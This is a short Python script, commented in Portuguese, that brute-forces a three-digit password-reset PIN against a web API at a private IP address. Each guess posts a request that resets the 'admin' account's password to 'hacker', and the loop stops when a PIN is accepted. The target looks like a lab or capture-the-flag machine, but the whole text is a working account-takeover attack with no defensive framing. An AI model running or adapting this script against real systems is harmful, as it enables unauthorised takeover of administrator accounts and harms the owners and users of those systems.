import requests

# Configurações da API
url = "http://192.168.2.129/api/v2/reset-password"
headers = {
    "Accept-Language": "en-US,en;q=0.9",
    "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Safari/537.36",
    "Content-Type": "application/json",
    "Accept": "*/*",
    "Origin": "http://192.168.2.129",
    "Referer": "http://192.168.2.129/reset-password",
    "Accept-Encoding": "gzip, deflate, br",
    "Connection": "keep-alive"
}

# Parâmetros fixos
username = "admin"
new_password = "hacker"

# Loop de força bruta para PIN de 3 dígitos
for pin in range(1000):  # 000 até 999
    reset_pin = str(pin).zfill(3)  # Garante que o PIN tenha 3 dígitos
    payload = {
        "username": username,
        "reset_pin": reset_pin,
        "new_password": new_password
    }

    response = requests.post(url, json=payload, headers=headers)

    # Verifica se o PIN está correto
    try:
        data = response.json()
        if data.get("status") != "error":
            print(f"[✔] PIN encontrado: {reset_pin}")
            print("Resposta:", data)
            break
    except ValueError:
        continue
